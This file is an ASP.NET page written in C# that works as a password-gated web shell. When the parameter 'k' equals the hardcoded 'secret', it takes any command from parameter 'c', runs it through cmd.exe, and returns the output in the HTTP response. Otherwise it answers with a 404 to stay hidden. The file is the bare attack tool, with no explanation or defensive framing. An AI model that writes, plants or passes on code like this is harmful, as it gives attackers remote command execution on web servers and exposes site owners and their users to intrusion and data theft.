<%@ Page Language="C#" %>
<%
string k = Request["k"];
string c = Request["c"];
if (k != "secret" || string.IsNullOrEmpty(c)) { Response.StatusCode = 404; Response.End(); }
Response.ContentType = "text/plain";
string shell = Environment.GetEnvironmentVariable("COMSPEC") ?? "cmd.exe";
var psi = new System.Diagnostics.ProcessStartInfo(shell, "/c " + c + " 2>&1");
psi.RedirectStandardOutput = true;
psi.UseShellExecute = false;
using (var p = System.Diagnostics.Process.Start(psi)) {
  Response.Write(p.StandardOutput.ReadToEnd());
  p.WaitForExit();
}
%>
